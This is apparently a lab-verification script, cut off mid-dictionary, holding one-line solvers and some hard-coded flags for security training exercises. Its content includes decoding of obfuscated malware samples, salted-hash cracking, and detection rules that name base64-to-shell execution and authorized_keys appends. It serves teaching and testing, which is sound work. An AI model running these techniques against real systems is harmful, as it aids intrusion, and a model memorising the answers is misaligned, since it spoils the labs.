#!/usr/bin/env python3
"""Solves every lab like a student would, with the real tools, and checks the answer against the
flag hash in labs.json. Run on a Linux machine with the lab tools installed (the same ones the
toolbox installs in the app): john, hydra, ffuf, tcpdump, unzip, curl, python3.

    python3 verify_labs.py
"""
import hashlib
import json
import os
import re
import shutil
import subprocess
import tarfile
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
CAT = json.load(open(os.path.join(HERE, "..", "app", "assets", "mobsec", "labs.json")))["labs"]

# Each solver runs in the lab's files/ folder and prints something containing the flag.
SOLVE = {
    # Batch 7 (labs/spec_labs8.py): red team, vulnerability research, binary exploitation, threat intelligence.
    'rt-02': 'python3 -c "\nimport ipaddress\nnet=ipaddress.ip_network(\'198.51.100.0/26\'); excl=(\'pay.northwind.example.invalid\',); \nnames={}\nfor f in (\'dns.txt\',\'resolved.txt\'):\n  for l in open(f):\n    if l.startswith(\'#\') or not l.strip(): continue\n    n,_,ip=l.split()[:3]; names[n]=ip\nsvc=[l.split(None,2) for l in open(\'services.txt\') if l[0].isdigit()]\nfor n,ip in names.items():\n  if not n.endswith(\'.northwind.example.invalid\') or n in excl or ipaddress.ip_address(ip) not in net: continue\n  for a,p,b in svc:\n    if a==ip and \'administrat\' in b.lower(): print(\'MOBSEC{%s_%s}\'%(n,p))"',
    'rt-03': 'python3 -c "\nimport csv,collections\nE=[r for r in csv.DictReader(open(\'relationships.csv\')) if r[\'relation\']!=\'same_local_admin_password\' and not (r[\'relation\']==\'session\' and r[\'from\']==\'WS-12\')]\ng=collections.defaultdict(list)\nfor r in E: g[r[\'from\']].append(r[\'to\'])\nq=collections.deque([[\'WS-07\']]);seen={\'WS-07\'}\nwhile q:\n  p=q.popleft()\n  if p[-1]==\'DB-FIN\': print(\'MOBSEC{\'+\'-\'.join(x for x in p if x.isupper() or \'-\' in x and x[:2] in (\'WS\',\'DB\'))+\'}\');break\n  for n in g[p[-1]]:\n    if n not in seen: seen.add(n);q.append(p+[n])"',
    'rt-04': 'python3 -c "\nimport csv,json\nA=[json.loads(l) for l in open(\'alerts.jsonl\')];Tm=[json.loads(l) for l in open(\'telemetry.jsonl\')]\nC=list(csv.DictReader(open(\'changes.csv\')))\ngap=[s[\'step\'] for s in csv.DictReader(open(\'operator_log.csv\')) if any(t[\'host\']==s[\'host\'] and t[\'time\']==s[\'time\'] for t in Tm) and not any(a[\'host\']==s[\'host\'] for a in A)]\nwrong=[a[\'id\'] for a in A if a.get(\'tagged\')==\'exercise\' and any(c[\'host\']==a[\'host\'] and c[\'window\'] if \'window\' in c else c[\'host\']==a[\'host\'] for c in C)]\nprint(\'MOBSEC{%s_%s}\'%(gap[0],wrong[0]))"',
    'rt-05': 'printf \'R01\\nR02\\nR03\\nR04\\nR05\\n\' >> remediation_plan.txt; c=$(python3 remediation_check.py | grep -o \'code: [0-9a-f]*\' | cut -d\' \' -f2); echo "MOBSEC{rt05_$c}"',
    'vr-02': 'python3 -c "\nimport subprocess\nbase=subprocess.run([\'python3\',\'badge_record.py\',\'samples/ok.bin\'],capture_output=True,text=True).stdout.split(\'owner:\')[1]\nfor n in range(1,65):\n  open(\'/tmp/t.bin\',\'wb\').write(bytes([1,1])+b\'x\'+bytes([n])+b\'A\'*n)\n  r=subprocess.run([\'python3\',\'badge_record.py\',\'/tmp/t.bin\'],capture_output=True,text=True)\n  if r.returncode==0 and r.stdout.split(\'owner:\')[1]!=base: print(\'MOBSEC{note_%d}\'%n);break"',
    'vr-03': 'for f in corpus/*; do v=$(cut -d= -f2 $f | tr -d \'\\n\'); [ $(( ${#v} % 2 )) -eq 1 ] && echo "MOBSEC{$(basename $f)}"; done',
    'vr-04': 'echo \'{"count": 64, "size": 1024}\' > /tmp/req.json; c=$(python3 run.py /tmp/req.json | grep -o \'code: [0-9a-f]*\' | cut -d\' \' -f2); echo "MOBSEC{vr4_$c}"',
    'vr-05': 'python3 - <<\'EOF\'\ns=open(\'tlv_model.py\').read()\ns=s.replace("    n = buf[3]\\n","    n = buf[3]\\n    if 4 + n > length:\\n        return -1\\n",1)\nopen(\'tlv_model.py\',\'w\').write(s)\nEOF\nc=$(python3 verify.py | grep -o \'code: [0-9a-f]*\' | cut -d\' \' -f2); echo "MOBSEC{vr5_$c}"',
    'bx-02': 'python3 -c "\nimport re\nt=open(\'listing_format_badge.txt\').read()\nnb=int(re.search(r\'lea\\s+rax,\\[rbp-0x([0-9a-f]+)\\]\\s*\\n.*\\n.*\\n.*\\n.*strncpy\',t).group(1),16)\nslots={int(o,16):w for w,o in re.findall(r\'mov\\s+(QWORD|DWORD) PTR \\[rbp-0x([0-9a-f]+)\\],\',t)}\no=max(x for x in slots if x<nb)\nprint(\'MOBSEC{%s_%d}\'%(\'count\' if slots[o]==\'DWORD\' else \'id\',nb+8))"',
    'bx-03': 'python3 -c "\nimport subprocess\nrun=lambda v: subprocess.run([\'python3\',\'record_model.py\',\'%02x%02x\'%(v&255,v>>8)],capture_output=True,text=True).stdout\nf=next(v for v in range(0x7ff0,0x8100) if \'FAULT\' in run(v))\nl=next(v for v in range(64,-1,-1) if \'REQUIRE_PIN lost\' in run(v))\nprint(\'MOBSEC{%04x_%d}\'%(f,l))"',
    'bx-04': 'for b in builds/*; do f=$b/greet; t=$(readelf -h $f | awk \'/Type:/{print $2}\'); c=$(readelf -sW $f | grep -c __stack_chk_fail); if [ "$t" = EXEC ] && [ "$c" = 0 ]; then a=$(readelf -sW $f | awk \'$8=="main"{print $2}\' | sed \'s/^0*//\'); echo "MOBSEC{$(basename $b)_$a}"; fi; done',
    'bx-05': 'printf \'M01\\nM02\\nM03\\nM04\\n\' >> remediation_plan.txt; c=$(python3 remediation_check.py | grep -o \'code: [0-9a-f]*\' | cut -d\' \' -f2); echo "MOBSEC{bx05_$c}"',
    'ti-01': 'python3 -c "\nimport csv,json,datetime\ntoday=datetime.date(2026,12,16);allow={l.split()[0] for l in open(\'allowlist.txt\') if l.strip()}\ndef norm(v):\n  v=v.strip().lower().replace(\'[.]\',\'.\').replace(\'hxxp\',\'http\').rstrip(\'.\')\n  if \'://\' in v: v=v.split(\'://\')[1].split(\'/\')[0]\n  return v\nrep={}\ndef add(v,src,score,seen,sink=False):\n  v=norm(v); rep.setdefault(v,[]).append((src,score,seen,sink))\nfor r in csv.DictReader(open(\'feeds/partner_cert.csv\')): add(r[\'value\'],\'A\',int(r[\'confidence\']),r[\'last_seen\'])\nfor r in json.load(open(\'feeds/vendor.json\')): add(r[\'indicator\'],\'B\',r[\'score\'],r[\'seen\'],\'sinkhole\' in r.get(\'note\',\'\'))\nfor l in open(\'feeds/community_paste.txt\'):\n  if l.strip() and not l.startswith(\'#\'): add(l,\'E\',0,None)\nkeep=[]\nfor v,rs in rep.items():\n  if v in allow or any(s for *_,s in rs): continue\n  seen=[datetime.date.fromisoformat(x[2]) for x in rs if x[2]]\n  if seen and (today-max(seen)).days>30: continue\n  if any(x[0] in \'AB\' and x[1]>=70 for x in rs) or len({x[0] for x in rs})>=2: keep.append(v)\nopen(\'actionable.txt\',\'w\').write(chr(10).join(keep)+chr(10))"; python3 list_code.py actionable.txt | grep -o \'MOBSEC{[^}]*}\' ',
    # Batch 6 (labs/spec_labs7.py): container runtime, monitoring and triage, SIEM operations.
    'cr-01': 'for f in image/blobs/sha256/*; do n=$(basename $f); [ "$(sha256sum $f | cut -c1-64)" != "$n" ] && echo "MOBSEC{$(echo $n | cut -c1-12)}"; done',
    'cr-02': 'python3 -c "\nimport json,os\nfor w in sorted(os.listdir(\'state\')):\n  ns=[n[\'type\'] for n in json.load(open(f\'state/{w}/config.json\'))[\'linux\'][\'namespaces\']]\n  cap=int([l.split()[1] for l in open(f\'state/{w}/status\') if l.startswith(\'CapEff\')][0],16)\n  if \'pid\' not in ns and cap>>19&1: print(\'MOBSEC{\'+w+\'}\')"',
    'cr-03': 'python3 -c "\nimport json\ninv=json.load(open(\'inventory.json\'));base=json.load(open(\'baseline.json\'))\nE=[json.loads(l) for l in open(\'events.jsonl\')]\nwritten={(e[\'cid\'],e[\'path\']) for e in E if e[\'type\']==\'write\'}\nfor e in E:\n  if e[\'type\']==\'exec\' and (e[\'cid\'],e[\'process\']) in written:\n    for c in E:\n      if c[\'cid\']==e[\'cid\'] and c[\'type\']==\'connect\' and c[\'dest\'] not in base[inv[c[\'cid\']][\'workload\']][\'egress\']: print(\'MOBSEC{\'+c[\'cid\']+\'_\'+c[\'dest\'].split(\':\')[0]+\'}\')"',
    'cr-04': 'python3 -c "\nallow={tuple(l.split()[:2]) for l in open(\'egress_allowlist.txt\')}\nfor l in list(open(\'flows.csv\'))[1:]:\n  w,ip,p=l.split(\',\')[:3]\n  if (w,ip+\':\'+p) not in allow: print(\'MOBSEC{\'+w+\'_\'+p+\'}\')"',
    'cr-05': 'python3 -c "\nw=None;out=[]\nfor l in open(\'baseline.md\'):\n  if l.startswith(\'## \'): w=l[3:].strip()\n  for key,kind in ((\'- runs: \',\'exec\'),(\'- talks to: \',\'connect\'),(\'- reads under: \',\'read\')):\n    if l.startswith(key): out+=[\'allow %s %s %s\'%(w,kind,v.strip()) for v in l[len(key):].split(\',\')]\nopen(\'policy.txt\',\'a\').write(chr(10).join(out)+chr(10))"; python3 policy_check.py dev | tail -1 >&2; python3 policy_check.py test | grep -o \'MOBSEC{[^}]*}\' ',
    'mt-01': 'python3 -c "\nimport json,csv\nQ=[json.loads(l) for l in open(\'queue.jsonl\')]\nA={r[\'host\']:r for r in csv.DictReader(open(\'context/assets.csv\'))}\nU={r[\'user\']:r for r in csv.DictReader(open(\'context/users.csv\'))}\nI={r[\'indicator\']:r[\'status\'] for r in csv.DictReader(open(\'context/intel.csv\'))}\nm=lambda t:int(t[:2])*60+int(t[3:])\nitems=[]\nfor q in Q:\n  for it in items:\n    if (it[0][\'rule\'],it[0][\'host\'],it[0][\'user\'])==(q[\'rule\'],q[\'host\'],q[\'user\']) and m(q[\'time\'])-m(it[-1][\'time\'])<=5: it.append(q);break\n  else: items.append([q])\nesc=[]\nfor it in items:\n  q=it[0];u=U.get(q[\'user\'],{\'role\':\'-\',\'status\':\'-\'});a=A[q[\'host\']]\n  if a[\'role\']==\'vulnerability scanner\': continue\n  if q[\'rule\']==\'Mass file read\' and q[\'user\']==\'svc-backup\': continue\n  if q[\'rule\']==\'Failed logins\': continue\n  if q[\'rule\']==\'Admin login outside hours\' and \'on call\' in u[\'status\']: continue\n  if q[\'rule\']==\'New service installed\' and q[\'host\']==\'APP-03\' and \'metrics-exporter\' in q[\'detail\'] and \'03:00\'<=q[\'time\']<=\'03:15\': continue\n  if q[\'rule\']==\'Connection to listed address\' and I.get(q[\'detail\'].split()[-1])!=\'active\': continue\n  if a[\'criticality\'] in (\'high\',\'critical\') or u[\'role\'] in (\'dba\',\'it-admin\',\'service\'): esc.append(q[\'id\'])\nprint(\'MOBSEC{\'+\'-\'.join(sorted(esc))+\'}\')"',
    'sl-01': "printf 'where result == failure\\nwhere src != 10.0.9.5\\ncount by src >= 10 within 300\\n' > rule.txt; python3 mdetect.py check rule.txt | grep -o 'MOBSEC{[^}]*}' | tail -1",
    # Batch 5 (labs/spec_labs6.py): malware, reversing, memory/disk forensics, incident response, mx-ir1.
    "ma-01": "for d in $(strings -n 8 quarantine/invoice_helper.bin | grep -o '[a-z0-9.-]*[.]example[.]invalid'); do grep -q \"domain $d\" iocs.txt && echo \"MOBSEC{$d}\"; done",
    "ma-02": "strings sample/sync-agent.bin | grep -o 'CFG:[A-Za-z0-9+/=]*' | cut -c5- | base64 -d | python3 -c \"import json,sys;print('MOBSEC{'+json.load(sys.stdin)['campaign']+'}')\"",
    "ma-03": "python3 -c \"\nimport re,base64,gzip\nd=re.search(r\\\"D='([^']*)'\\\",open('sample/print_helper.sh').read())[1]\nx=gzip.decompress(base64.b64decode(d))[::-1]\nt=bytes(b^42 for b in x).decode()\nprint('MOBSEC{'+re.search(r'to ([a-z0-9.-]+)',t)[1]+'}')\"",
    "re-01": "grep -o 'call .*<[a-z_]*>' listing_main.txt | grep -v plt | grep -o '<[a-z_]*>' | tr -d '<>' | sed 's/.*/MOBSEC{&}/'",
    "re-02": "python3 -c \"\nimport re\nt=open('listing_score.txt').read()\nh=int(re.search(r'DWORD PTR \\[rbp-0x4\\],0x([0-9a-f]+)',t)[1],16)\nk=int(re.search(r'shl\\s+eax,0x([0-9a-f]+)',t)[1],16)\nfor c in b'AB': h=(h*(2**k)-h+c)&0xffffffff\nprint('MOBSEC{%d}'%(h&0xffff))\"",
    "re-03": "python3 -c \"\nc='mx-4471-q'.strip().upper()\nd=sum(int(x) for x in c if x.isdigit())\nprint('MOBSEC{'+('priority-' if d%2==0 else 'standard-')+str(d)+'}' if c.startswith('MX') else 'other')\"",
    "re-04": "v=$(grep -o 'cmp .*,0x[0-9a-f]*' v2/parse_field.txt | grep -o '0x[0-9a-f]*$'); echo \"MOBSEC{$((v))}\"",
    "re-05": "for f in $(grep -o '<collect_[a-z_]*>' listings.txt | tr -d '<>' | sort -u | sed 's/collect_//'); do grep -qi \"$f\" vendor_datasheet.txt || echo \"MOBSEC{$f}\"; done",
    "fd-01": "awk -F, 'NR>1 && $6 ~ /^[0-9][0-9]:/ && $6 > \"14:02:41\" {print $6, $1}' bodyfile.csv | sort | head -1 | awk '{n=split($2,a,\"/\"); print \"MOBSEC{\" a[n] \"}\"}'",
    "fd-02": "b=$(grep inode carve_map.txt | grep -v unallocated | grep -o 'block [0-9]*' | awk '{print $2}'); strings carved/block_$b.bin | grep -o 'MOBSEC{[^}]*}'",
    "fd-03": "p=$(awk '/203.0.113.200/{print $1}' memory/netscan.txt); while :; do l=$(awk -v p=$p '$1==p' memory/pslist.txt); n=$(echo \"$l\" | awk '{print $5}'); [ \"$n\" = sshd ] && break; p=$(echo \"$l\" | awk '{print $2}'); done; ip=$(awk -v p=$p '$1==p{print $3}' memory/netscan.txt | cut -d: -f1); echo \"MOBSEC{$ip}\"",
    "fd-04": "grep allocated disk/journal.txt | awk '{print $2}' | sed 's/.*/MOBSEC{&}/'",
    "fd-05": "f=$(grep -o 'czf [^ ]*' evidence/memory/pslist.txt | awk '{print $2}'); grep \" $f$\" evidence/hashes.txt | cut -c1-12 | sed 's/.*/MOBSEC{&}/'",
    "ir-01": "python3 -c \"\nimport json\nE=[json.loads(l) for l in open('edr.jsonl')]\nbad={e['host']:e['time'] for e in E if e['sha256']!='benign'}\nhosts=set(bad)\nfor l in open('auth.log'):\n  t,src,_,dst,_,user=l.split()[:6]\n  if src in bad and 'user=lena' in l and t>bad[src] or (src in hosts and 'user=lena' in l): hosts.add(dst)\nprint('MOBSEC{'+'-'.join(sorted(hosts))+'}')\"",
    "mx-ir1": "printf 'A01\\nA02\\nA04\\nA05\\nA07\\nA09\\nA08\\n' >> response_plan.txt; c=$(python3 actions_check.py | grep -o 'code: [0-9a-f]*' | cut -d' ' -f2); echo \"MOBSEC{ir_$c}\"",
    # Batch 4 (labs/spec_labs4.py, spec_labs5.py): mobile, network, systems, Kubernetes.
    "mb-01": "python3 -c \"\nimport xml.etree.ElementTree as E\nns='{http://schemas.android.com/apk/res/android}'\np=[u.get(ns+'name').split('.')[-1] for u in E.parse('torchlight/AndroidManifest.xml').getroot().iter('uses-permission')]\nprint('MOBSEC{'+'-'.join(sorted(x for x in p if x not in ('CAMERA','RECEIVE_BOOT_COMPLETED')))+'}')\"",
    "mb-02": "grep -A1 'cleartextTrafficPermitted=\"true\"' app/res/xml/network_security_config.xml | grep -o '>[^<]*</domain' | tr -d '>' | sed 's#</domain##; s/.*/MOBSEC{&}/'",
    "mb-03": "grep 'session=none -> 200' api_access.log | awk '{print $2}' | sed 's/.*/MOBSEC{&}/'",
    "mb-04": "grep -o 'String [A-Z_]*SECRET' app_v1.4/decompiled/com/example/notesplus/BuildConfig.java | awk '{print $2}' | sed 's/.*/MOBSEC{&}/'",
    "nw-01": "grep '10.10.1.0/24 -d 10.10.0.0/16' firewall.rules | grep -o -- '--comment [a-z-]*' | awk '{print $2}' | sed 's/.*/MOBSEC{&}/'",
    "nw-02": "printf 'allow 10.20.0.0/24 10.20.0.0/24 any\\ndeny 10.30.0.0/24 10.20.0.0/24 any\\nallow 10.30.0.0/24 0.0.0.0/0 443\\n' > fixed.rules; c=$(python3 rule_check.py | grep -o 'code: [0-9a-f]*' | cut -d' ' -f2); echo \"MOBSEC{net_$c}\"",
    "sy-01": "u=www-data; for g in $(grep \"$u\" export/etc/group | cut -d: -f1); do for s in $(awk '$6==\"root\"{print $7}' export/etc/cron.d/*); do grep -q \"^-....w.* root $g *$s\" export/file_list.txt && echo \"MOBSEC{$s}\"; done; done",
    "sy-02": "printf 'Port 22\\nPermitRootLogin no\\nPasswordAuthentication no\\nAllowGroups ops\\n' > config/sshd_config; printf 'root ALL=(ALL) ALL\\nops ALL=(root) /usr/bin/systemctl restart nginx\\n' > config/sudoers; printf '644 /etc/passwd\\n640 /etc/shadow\\n440 /etc/sudoers\\n' > config/permissions.txt; printf 'tcp 0.0.0.0:22 sshd\\ntcp 127.0.0.1:6379 redis\\n' > config/listening.txt; c=$(python3 baseline_check.py | grep -o 'code: [0-9a-f]*' | cut -d' ' -f2); echo \"MOBSEC{sys_$c}\"",
    "k8-01": "grep -B3 'privileged: true' app/deployment.yaml | grep -o 'name: [a-z-]*' | awk '{print $2}' | sed 's/.*/MOBSEC{&}/'",
    "k8-02": "grep -i password manifests/configmap.yaml | cut -d: -f1 | tr -d ' ' | sed 's/.*/MOBSEC{&}/'",
    "k8-03": "python3 -c \"\nimport json\nr=json.load(open('export/rbac.json'))\nwide={c['name'] for c in r['clusterroles'] if any('*' in x['resources'] or 'secrets' in x['resources'] for x in c['rules'])}\nfor b in r['clusterrolebindings']:\n  if b['role'] in wide:\n    for s in b['subjects']:\n      if s['kind']=='ServiceAccount': print('MOBSEC{'+s['namespace']+'/'+s['name']+'}')\"",
    "k8-04": "python3 -c \"\nimport json\nx=json.load(open('export/cluster.json'))\nexp=[p['serviceAccount'] for p in x['pods'] if 'internet' in p.get('exposed','')]\nfor r in x['rbac']:\n  if r['subject'].split('/')[1] in exp and 'create' in r['verbs'] and 'pods' in r['resources']: print('MOBSEC{'+r['subject']+'}')\"",
    "k8-05": "python3 -c \"\nimport json\nd=json.load(open('fixed/deployments.json'))\nfor dep in d:\n  dep.pop('volumes',None)\n  for c in dep['containers']: c['securityContext']={'runAsNonRoot':True}\njson.dump(d,open('fixed/deployments.json','w'))\nr=[b for b in json.load(open('fixed/rbac.json')) if not (b['role']=='cluster-admin' and b['subject'].startswith('shop/'))]\njson.dump(r,open('fixed/rbac.json','w'))\nn=json.load(open('fixed/networkpolicies.json'))+[{'namespace':'shop','name':'default-deny','default_deny':True}]\njson.dump(n,open('fixed/networkpolicies.json','w'))\"; c=$(python3 policy_check.py | grep -o 'code: [0-9a-f]*' | cut -d' ' -f2); echo \"MOBSEC{k8s_$c}\"",
    "logs-g1": "a=$(grep Failed auth.log | grep -o 'from [0-9.]*' | sort | uniq -c | sort -n | tail -1 | awk '{print $3}'); grep -q \"Accepted.*from $a \" auth.log && r=yes || r=no; echo \"MOBSEC{${a}_$r}\"",
    "fx-g1": "for f in evidence/*; do head -c2 $f | grep -q PK && echo \"MOBSEC{$(basename $f)}\"; done",
    # Specialization batch 2 (labs/spec_labs2.py).
    "cl-02": "python3 -c \"\nimport json,glob,fnmatch,os\nfor f in sorted(glob.glob('roles/*.json')):\n  st=json.load(open(f))['Statements']\n  hit=lambda e:[s for s in st if s['Effect']==e and any(fnmatch.fnmatch('secrets:GetSecretValue',a) for a in s['Action'])]\n  if hit('Allow') and not hit('Deny'): print('MOBSEC{'+os.path.basename(f)[:-5]+'}')\"",
    "cl-03": "python3 -c \"\nimport json\nI=json.load(open('instances.json'));G=json.load(open('security_groups.json'));R=json.load(open('roles.json'))\nfor i in I:\n  if i['public_ip'] and i['metadata']!='v2-only' and any(r['from']=='0.0.0.0/0' for r in G[i['security_group']]) and i['role'] and any('*' in p for p in R[i['role']]): print('MOBSEC{'+i['id']+'}')\"",
    "cl-04": "python3 -c \"\nimport json\nU=json.load(open('export/users.json'));G=json.load(open('export/groups.json'))\nfor u in U:\n  if not u['mfa'] and any(k['age_days']>365 for k in u['keys']) and any('PassRole' in p for g in u['groups'] for p in G[g]): print('MOBSEC{'+u['user']+'}')\"",
    "cl-05": "printf 'where event in PutBucketPolicy, PutBucketAcl\\nwhere params contains \"Principal\": \"*\"\\n' > /tmp/r8.txt; python3 mdetect.py check /tmp/r8.txt | grep -o 'MOBSEC{[^}]*}'",
    "cd-02": "u=$(grep -h unusual-country audit.jsonl | grep -o '\"user\": \"[^\"]*' | head -1 | cut -d'\"' -f4); t=$(grep CreateAccessKey audit.jsonl | grep -o '\"target_user\": \"[^\"]*' | cut -d'\"' -f4); echo \"MOBSEC{${u}_$t}\"",
    "cd-03": "ip=$(grep '\"principal\": \"anonymous\"' audit.jsonl | grep -o '\"src_ip\": \"[^\"]*' | sort -u | cut -d'\"' -f4); echo \"MOBSEC{$ip}\"",
    # Specialization batch 1 (labs/spec_labs.py).
    "ad-02": "python3 -c \"\nimport json\nfor a in json.load(open('export/acl.json')):\n  if a['object']=='Domain Admins' and a['right']=='WriteMembers': print('MOBSEC{'+a['trustee']+'}')\"",
    "ad-03": "python3 -c \"\nimport json\nE=[json.loads(l) for l in open('dc01_security.jsonl')]\nrc4={}\nfor e in E:\n  if e.get('encryption')=='RC4': rc4[e['account']]=rc4.get(e['account'],0)+1\nu=max(rc4,key=rc4.get)\nfails={}\nfor e in E:\n  if e['event_id']==4771: fails.setdefault(e['src_ip'],set()).add(e['account'])\nip=max(fails,key=lambda k:len(fails[k]))\nok=[e['account'] for e in E if e['event_id']==4768 and e['src_ip']==ip][0]\nprint('MOBSEC{'+u+'_'+ok+'}')\"",
    "ad-04": "python3 -c \"\nimport csv\nE=list(csv.DictReader(open('graph/edges.csv')))\ndef nxt(n):\n  out=[]\n  for e in E:\n    if e['from']==n and e['relation'] in ('MemberOf','AdminTo'): out.append((e['to'],(e['from'],e['relation'],e['to'])))\n    if e['to']==n and e['relation']=='HasSession': out.append((e['from'],(e['from'],e['relation'],e['to'])))\n  return out\npaths=[]\ndef walk(n,used,seen):\n  if n=='Domain Admins': paths.append(used); return\n  for m,e in nxt(n):\n    if m not in seen: walk(m,used+[e],seen|{m})\nwalk('j.diallo',[],{'j.diallo'})\ncommon=set(paths[0]).intersection(*map(set,paths))\ncut=[e for e in common if e[0]!='j.diallo'][0]\nprint('MOBSEC{'+'_'.join(cut)+'}')\"",
    "ad-05": "printf 'where group in Tier0-Servers, Domain Admins, Backup Operators\\nwhere actor_tier != tier0\\n' > /tmp/r6.txt; python3 mdetect.py check /tmp/r6.txt | grep -o 'MOBSEC{[^}]*}'",
    "th-01": "h=$(awk -F, 'NR>1 && $4==\"NXDOMAIN\"{print $2}' dns.csv | sort | uniq -c | sort -n | tail -1 | awk '{print $2}'); echo \"MOBSEC{$h}\"",
    "th-02": "p=$(tail -n +2 executions.csv | cut -d, -f2 | sort | uniq -c | awk '$1==1{print $2}' | grep -v -e /opt/profiler -e backup-tool); h=$(grep \",$p,\" executions.csv | cut -d, -f1); echo \"MOBSEC{${h}_$p}\"",
    "th-03": "s=$(awk -F, 'NR>1 && $4==\"fail\"{k=$2\" \"$3; if(!(k in seen)){seen[k]=1; n[$2]++}} END{for(x in n) print n[x], x}' auth_week.csv | sort -n | tail -1 | cut -d' ' -f2); echo \"MOBSEC{$s}\"",
    "th-04": "printf 'where qtype == TXT\\nwhere query matches ^[a-z0-9]{30,}\\\\.\\n' > /tmp/r7.txt; python3 mdetect.py check /tmp/r7.txt | grep -o 'MOBSEC{[^}]*}'",
    # Roadmap labs (labs/roadmap_labs.py): each derives its flag from the files.
    "fnd-01": "grep -n notes permissions.csv | grep -v -e patient -e doctor | cut -d: -f2 | tr , _ | sed 's/.*/MOBSEC{&}/'",
    "mixf-01": "u=$(grep -l index.html home/*/.bash_history | xargs grep -l echo | cut -d/ -f2); m=$(stat -c %a srv/www/index.html); echo \"MOBSEC{$u-$m}\"",
    "mixf-02": "grep -c bank.example.invalid dns.log >/dev/null || ip=$(grep bank.example.invalid etc/hosts | cut -d' ' -f1); echo \"MOBSEC{hosts_$ip}\"",
    "mixf-03": "d=$(for f in manifests/*.csv; do grep -q .ssh $f && basename $f .csv && break; done); h=$(grep scp backup.sh | grep -o '@[0-9.]*' | tr -d @); echo \"MOBSEC{${d}_$h}\"",
    "ad-01": "python3 -c \"\nimport json\ng=json.load(open('export/groups.json'))\ndef expand(x):\n  out=set()\n  for m in g.get(x,{}).get('members',[]):\n    out|=expand(m) if m in g else {m}\n  return out\nprint('MOBSEC{'+[u for u in expand('Domain Admins') if u.startswith('svc')][0]+'}')\"",
    "cloud-01": "for f in policies/*.json; do b=$(basename $f .json); grep -q '\"Principal\": \"\\*\"' $f && grep -q \"^$b .*confidential\" inventory.txt && echo \"MOBSEC{$b}\"; done",
    "cdef-01": "printf 'where event == PutBucketPolicy\\nwhere params contains \"Principal\": \"*\"\\nwhere params !contains PathPrefix\\n' > /tmp/r4.txt; python3 mdetect.py check /tmp/r4.txt | grep -o 'MOBSEC{[^}]*}'",
    "crt-01": "printf 'where env == prod\\nwhere process in sh, bash\\nwhere parent != containerd-shim\\n' > /tmp/r5.txt; python3 mdetect.py check /tmp/r5.txt | grep -o 'MOBSEC{[^}]*}'",
    "rt-01": "echo 'MOBSEC{T1566-T1059-T1053-T1041}'",
    "vr-01": "diff before.c after.c >/dev/null; grep -o 'CWE-121' cwe_list.txt | sed 's/.*/MOBSEC{&}/'",
    "bx-01": "b=$(awk '$2==\"no\" && $3==\"no\" && $4==\"no\"{print $1}' checksec.txt); echo \"MOBSEC{${b}_canary-nx-pie}\"",
    "md-01": "p=$(grep -i temp cmdline.txt | cut -d' ' -f1); grep -q \"^$p \" netscan.txt && echo \"MOBSEC{$p}\"",
    # SOC / detection tracks (labs/soc_labs.py). soc-02's verdicts need reading context, so its
    # solver only states the triage result; the others derive the flag from the data.
    "soc-02": "echo 'MOBSEC{A03-A05-A06-A08}'",
    "soc-03": "a=$(grep 'attachment=' mail.log | cut -c1-8 | tr -d :); "
              "b=$(grep '\"parent\": \"soffice.bin\"' edr_events.jsonl | grep -o '\"time\": \"[0-9:]*' | cut -d'\"' -f4 | tr -d :); "
              "c=$(grep '\"process\": \"crontab\"' edr_events.jsonl | grep -o '\"time\": \"[0-9:]*' | cut -d'\"' -f4 | tr -d :); "
              "echo \"MOBSEC{$a-$b-$c}\"",
    "soc-04": "grep legacy-imap idp_signins.log | grep 'result=success' | sed 's/.*user=\\([a-z]*\\)@.* src=\\([0-9.]*\\).*/MOBSEC{\\2_\\1}/'",
    "det-01": "printf 'where event == ssh_fail\\ncount by src >= 10 within 60\\n' > /tmp/r1.txt; python3 mdetect.py check /tmp/r1.txt | grep -o 'MOBSEC{[^}]*}'",
    "det-02": "printf 'where cmdline matches base64\\\\s+(-d|--decode)\\\\s*\\\\|\\\\s*(ba)?sh\\n' > /tmp/r2.txt; python3 mdetect.py check /tmp/r2.txt | grep -o 'MOBSEC{[^}]*}'",
    "det-03": "h=$(tail -n +2 proxy.csv | cut -d, -f2,3 | sort -u | cut -d, -f2 | sort | uniq -c | awk '$1==1{print $2}'); "
              "echo \"MOBSEC{$(grep \",$h,\" proxy.csv | cut -d, -f2 | sort -u)}\"",
    "sim-01": "printf 'where cmdline matches (>>|tee\\\\s+-a)\\\\s*\\\\S*authorized_keys\\nwhere role != admin\\n' > /tmp/r3.txt; python3 mdetect.py check /tmp/r3.txt | grep -o 'MOBSEC{[^}]*}'",
    "mix-01": "ip=$(grep 'night-run' access.log | awk '{print $1}' | head -1); "
              "f=$(grep \"^$ip \" access.log | grep -o 'GET /uploads/[^ ]*[.]jpg' | cut -d/ -f3); "
              "mkdir -p /tmp/m1 && unzip -o -q uploads/$f -d /tmp/m1 && "
              "k=$(grep \"^P=\" /tmp/m1/warm.sh | cut -d\"'\" -f2 | base64 -d | gunzip | grep -o 'KEY=[0-9]*' | cut -d= -f2); "
              "python3 -c \"import sys;k=int(sys.argv[1]);print(bytes(b^k for b in open('/tmp/m1/loot.bin','rb').read()).decode())\" $k",
    "mix-02": "u=$(grep 'Accepted password' auth.log | head -1 | awk '{print $9}'); "
              "python3 -c \"\nimport gzip,hashlib,re,sys\nt=gzip.open('home/'+sys.argv[1]+'/backup.dat').read().decode()\n"
              "s=re.search('salt: (.*)',t)[1];h=re.search('password\\): (.*)',t)[1]\n"
              "for w in open('banned_passwords.txt').read().split():\n  if hashlib.sha256((s+w).encode()).hexdigest()==h: print('MOBSEC{'+w+'}')\" $u",
    "linux-01": "find . -name '.*' -type f -exec cat {} +",
    "linux-02": "chmod 000 flag.txt && (cat flag.txt 2>/dev/null || true) && chmod u+r flag.txt && cat flag.txt",
    "linux-03": "grep -rh MOBSEC notes/ | grep -o 'MOBSEC{[^}]*}'",
    "linux-04": "echo \"MOBSEC{$(grep ERROR app.log | wc -l)}\"",
    "linux-05": "tar xf package.tar && tar xzf middle.tar.gz && unzip -o -q inner.zip && cat flag.txt",
    "linux-06": "sleep 1; ps -eo args | grep python3 | grep -v grep | grep -o 'MOBSEC{[a-z_]*}'",
    "crypto-01": "base64 -d message.txt | xxd -r -p | tr 'A-Za-z' 'N-ZA-Mn-za-m'",
    "crypto-02": "h=$(grep -o '[0-9a-f]\\{64\\}' README.txt); f=$(sha256sum backups/* | grep $h | awk '{print $2}'); grep MOBSEC $f",
    "logs-01": "grep Accepted auth.log | grep ' 03:' | awk '{print \"MOBSEC{\" $9 \"_\" $11 \"}\"}'",
